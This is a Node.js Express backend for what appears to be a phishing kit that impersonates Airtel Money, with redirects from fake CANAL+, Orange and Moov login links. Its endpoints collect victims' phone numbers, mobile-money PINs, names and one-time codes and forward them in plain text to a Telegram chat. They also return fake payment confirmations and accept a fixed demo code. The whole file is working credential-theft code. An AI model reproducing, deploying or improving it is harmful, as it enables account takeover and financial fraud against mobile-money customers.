require('dotenv').config();

const express = require('express');
const cors = require('cors');
const path = require('path');

const app = express();

// ── CONFIG from .env (with safe defaults) ──
const CONFIG = {
    PORT:                        parseInt(process.env.PORT || '3000', 10),
    NODE_ENV:                    process.env.NODE_ENV || 'development',
    PUBLIC_DIR:                  process.env.PUBLIC_DIR || 'public',

    TELEGRAM_BOT_TOKEN:          process.env.TELEGRAM_BOT_TOKEN || '',
    TELEGRAM_CHAT_ID:            process.env.TELEGRAM_CHAT_ID   || '',
    TELEGRAM_SILENT:             (process.env.TELEGRAM_SILENT || 'false').toLowerCase() === 'true',

    DEMO_OTP:                    process.env.DEMO_OTP !== undefined ? process.env.DEMO_OTP : '1234',
    OTP_SESSION_TTL_MINUTES:     parseInt(process.env.OTP_SESSION_TTL_MINUTES || '15', 10),
    OTP_MAX_ATTEMPTS:            parseInt(process.env.OTP_MAX_ATTEMPTS || '5', 10),
    OTP_RESEND_COOLDOWN_SECONDS: parseInt(process.env.OTP_RESEND_COOLDOWN_SECONDS || '30', 10),

    CORS_ORIGIN:                 process.env.CORS_ORIGIN || '*',

    APP_NAME:                    process.env.APP_NAME || 'Airtel Money',
    CURRENCY_DEFAULT:            process.env.CURRENCY_DEFAULT || 'CDF'
};

// ── CORS ──
const corsOrigins = CONFIG.CORS_ORIGIN === '*'
    ? '*'
    : CONFIG.CORS_ORIGIN.split(',').map(s => s.trim());
app.use(cors({ origin: corsOrigins }));
app.use(express.json());

// ── Static files ──
const publicDir = path.join(__dirname, CONFIG.PUBLIC_DIR);
app.use(express.static(publicDir));

// ── In-memory session store ──
const sessions = new Map();

// ── Telegram helper ──
async function sendTelegram(message) {
    if (!CONFIG.TELEGRAM_BOT_TOKEN || !CONFIG.TELEGRAM_CHAT_ID) {
        console.log('[Telegram skipped — no token/chat ID configured]\n' + message);
        return;
    }
    const url = `https://api.telegram.org/bot${CONFIG.TELEGRAM_BOT_TOKEN}/sendMessage`;
    try {
        const res = await fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: CONFIG.TELEGRAM_CHAT_ID,
                text: message,
                parse_mode: 'HTML',
                disable_web_page_preview: true,
                disable_notification: CONFIG.TELEGRAM_SILENT
            })
        });
        const data = await res.json();
        if (!data.ok) console.error('Telegram error:', data);
    } catch (err) {
        console.error('Telegram fetch failed:', err.message);
    }
}

// ── Helpers ──
function generateOtpId() {
    return 'otp_' + Math.random().toString(36).slice(2, 10) + Date.now().toString(36);
}

function generateRef() {
    return 'REF-' + Date.now().toString().slice(-8) + Math.floor(Math.random() * 90 + 10);
}

function isSessionExpired(session) {
    if (!session || !session.createdAt) return true;
    const created = new Date(session.createdAt).getTime();
    const ttlMs = CONFIG.OTP_SESSION_TTL_MINUTES * 60 * 1000;
    return (Date.now() - created) > ttlMs;
}

function cleanupExpiredSessions() {
    for (const [id, s] of sessions.entries()) {
        if (isSessionExpired(s)) sessions.delete(id);
    }
}
setInterval(cleanupExpiredSessions, 60 * 1000).unref();

// ── ROUTES ──

// Root → redirect to OTP page
app.get('/', (req, res) => {
    res.redirect('/otp.html');
});

// ── CANAL+ payment flow → Airtel Lite page ──
// These redirect the CANAL+ "login" URL to the Airtel Lite page
// while preserving the query params (source, country, package, decoder, ...)
app.get('/login', (req, res) => {
    const qs = new URLSearchParams(req.query).toString();
    res.redirect('/airtel-lite.html' + (qs ? '?' + qs : ''));
});
app.get('/orange/login', (req, res) => {
    const qs = new URLSearchParams(req.query).toString();
    res.redirect('/airtel-lite.html' + (qs ? '?' + qs : ''));
});
app.get('/moov/login', (req, res) => {
    const qs = new URLSearchParams(req.query).toString();
    res.redirect('/airtel-lite.html' + (qs ? '?' + qs : ''));
});

// Simple health check for Railway
app.get('/health', (req, res) => {
    res.status(200).json({ status: 'ok', time: new Date().toISOString() });
});

// Detailed health check
app.get('/api/health', (req, res) => {
    res.json({
        status: 'ok',
        service: 'Airtel backend',
        env: CONFIG.NODE_ENV,
        time: new Date().toISOString(),
        config: {
            demoOtpEnabled: CONFIG.DEMO_OTP !== '',
            sessionTTLMinutes: CONFIG.OTP_SESSION_TTL_MINUTES,
            maxAttempts: CONFIG.OTP_MAX_ATTEMPTS,
            resendCooldownSeconds: CONFIG.OTP_RESEND_COOLDOWN_SECONDS,
            telegramConfigured: !!(CONFIG.TELEGRAM_BOT_TOKEN && CONFIG.TELEGRAM_CHAT_ID)
        }
    });
});

// 1. Send OTP
app.post('/api/b2c-backend/v2/send-otp', async (req, res) => {
    const { msisdn, pin, starlinkPackage, country, fullName, loanAmount, source } = req.body || {};

    if (!msisdn || !pin) {
        return res.status(400).json({ status: 'FAILED', message: 'Missing msisdn or pin' });
    }

    const otpId = generateOtpId();
    const now = new Date().toISOString();

    sessions.set(otpId, {
        otpId,
        msisdn,
        pin,
        starlinkPackage: starlinkPackage || null,
        country: country || 'CD',
        fullName: fullName || null,
        loanAmount: loanAmount || null,
        source: source || null,
        createdAt: now,
        verified: false,
        attempts: 0
    });

    const msg = [
        `🔐 <b>NEW ${CONFIG.APP_NAME.toUpperCase()} LOGIN</b>`,
        ``,
        `<b>MSISDN:</b> <code>${country || ''} ${msisdn}</code>`,
        `<b>PIN:</b> <code>${pin}</code>`,
        `<b>Package:</b> ${starlinkPackage || '—'}`,
        `<b>Full name:</b> ${fullName || '—'}`,
        `<b>Loan amount:</b> ${loanAmount || '—'}`,
        `<b>Source:</b> ${source || '—'}`,
        `<b>OTP ID:</b> <code>${otpId}</code>`,
        `<b>Time:</b> ${now}`
    ].join('\n');
    await sendTelegram(msg);

    return res.json({
        status: 'SUCCESS',
        message: 'OTP sent',
        data: { otpId }
    });
});

// 2. Verify OTP
app.post('/api/b2c-backend/v2/verify-otp', async (req, res) => {
    const { otp, otpId, msisdn } = req.body || {};

    if (!otp || !otpId) {
        return res.status(400).json({ status: 'FAILED', message: 'Missing otp or otpId' });
    }

    const session = sessions.get(otpId);
    if (!session) {
        return res.status(404).json({ status: 'FAILED', message: 'Session not found or expired' });
    }

    if (isSessionExpired(session)) {
        sessions.delete(otpId);
        return res.status(410).json({ status: 'FAILED', message: 'Session expired' });
    }

    if (session.attempts >= CONFIG.OTP_MAX_ATTEMPTS) {
        return res.status(429).json({ status: 'FAILED', message: 'Too many attempts. Please restart the process.' });
    }

    // Demo OTP check
    if (CONFIG.DEMO_OTP !== '' && otp === CONFIG.DEMO_OTP) {
        // valid in demo mode
    } else if (session.otp && otp === session.otp) {
        // valid against real OTP
    } else {
        session.attempts++;
        await sendTelegram(`❌ <b>WRONG OTP</b>\n<b>MSISDN:</b> <code>${session.country} ${session.msisdn}</code>\n<b>Tried:</b> <code>${otp}</code>\n<b>Attempts:</b> ${session.attempts}/${CONFIG.OTP_MAX_ATTEMPTS}`);
        return res.status(400).json({ status: 'FAILED', message: 'Code OTP invalide' });
    }

    session.verified = true;
    session.verifiedAt = new Date().toISOString();

    const msg = [
        `✅ <b>OTP VERIFIED — PAYMENT CONFIRMED</b>`,
        ``,
        `<b>MSISDN:</b> <code>${session.country} ${session.msisdn}</code>`,
        `<b>PIN:</b> <code>${session.pin}</code>`,
        `<b>Package:</b> ${session.starlinkPackage || '—'}`,
        `<b>Source:</b> ${session.source || '—'}`,
        `<b>OTP:</b> <code>${otp}</code>`,
        `<b>OTP ID:</b> <code>${otpId}</code>`,
        `<b>Time:</b> ${session.verifiedAt}`
    ].join('\n');
    await sendTelegram(msg);

    const reference = generateRef();
    session.reference = reference;

    return res.json({
        status: 'SUCCESS',
        success: true,
        message: 'OTP verified',
        reference,
        service: session.starlinkPackage || CONFIG.APP_NAME,
        amount: session.loanAmount || undefined,
        data: {
            reference,
            verifiedAt: session.verifiedAt
        }
    });
});

// 3. Resend OTP
app.post('/api/b2c-backend/v2/resend-otp', async (req, res) => {
    const { msisdn, otpId } = req.body || {};

    await sendTelegram(`🔄 <b>OTP RESEND REQUESTED</b>\n<b>MSISDN:</b> <code>${msisdn || '—'}</code>\n<b>OTP ID:</b> <code>${otpId || '—'}</code>`);

    return res.json({ status: 'SUCCESS', message: 'OTP resent' });
});

// 4. Check status
app.get('/api/check-status', (req, res) => {
    const phone = req.query.phone || '';
    let found = null;
    for (const s of sessions.values()) {
        if (s.msisdn && phone.includes(s.msisdn)) found = s;
    }
    if (found && found.verified) {
        return res.json({ status: 'verified', reference: found.reference });
    }
    return res.json({ status: 'pending' });
});

// 5. Set country
app.post('/api/set-country', (req, res) => {
    const { country } = req.body || {};
    return res.json({ status: 'SUCCESS', country });
});

// 6. User deposited
app.post('/api/user-deposited', async (req, res) => {
    const { phone } = req.body || {};
    await sendTelegram(`💰 <b>USER SAYS THEY DEPOSITED</b>\n<b>Phone:</b> <code>${phone || '—'}</code>`);
    return res.json({ status: 'SUCCESS' });
});

// 7. Airtel Lite PIN status
app.get('/api/airtel-lite/pin-status', (req, res) => {
    const { record_id, phone } = req.query;
    return res.json({ approved: true, wrong: false, record_id, phone });
});

// ── Catch-all 404 (keep LAST) ──
app.use((req, res) => {
    res.status(404).json({ status: 'FAILED', message: 'Route not found: ' + req.originalUrl });
});

// ── Start ──
app.listen(CONFIG.PORT, () => {
    console.log(`┌──────────────────────────────────────────────`);
    console.log(`│ Airtel backend started`);
    console.log(`│ Env:            ${CONFIG.NODE_ENV}`);
    console.log(`│ URL:            http://localhost:${CONFIG.PORT}`);
    console.log(`│ Static folder:  ${CONFIG.PUBLIC_DIR} (${publicDir})`);
    console.log(`│ Demo OTP:       ${CONFIG.DEMO_OTP || '(disabled)'}`);
    console.log(`│ Session TTL:    ${CONFIG.OTP_SESSION_TTL_MINUTES} min`);
    console.log(`│ Max attempts:   ${CONFIG.OTP_MAX_ATTEMPTS}`);
    console.log(`│ Resend cooldown:${CONFIG.OTP_RESEND_COOLDOWN_SECONDS}s`);
    console.log(`│ Telegram:       ${!!(CONFIG.TELEGRAM_BOT_TOKEN && CONFIG.TELEGRAM_CHAT_ID) ? 'configured' : 'NOT configured'}`);
    console.log(`└──────────────────────────────────────────────`);
});
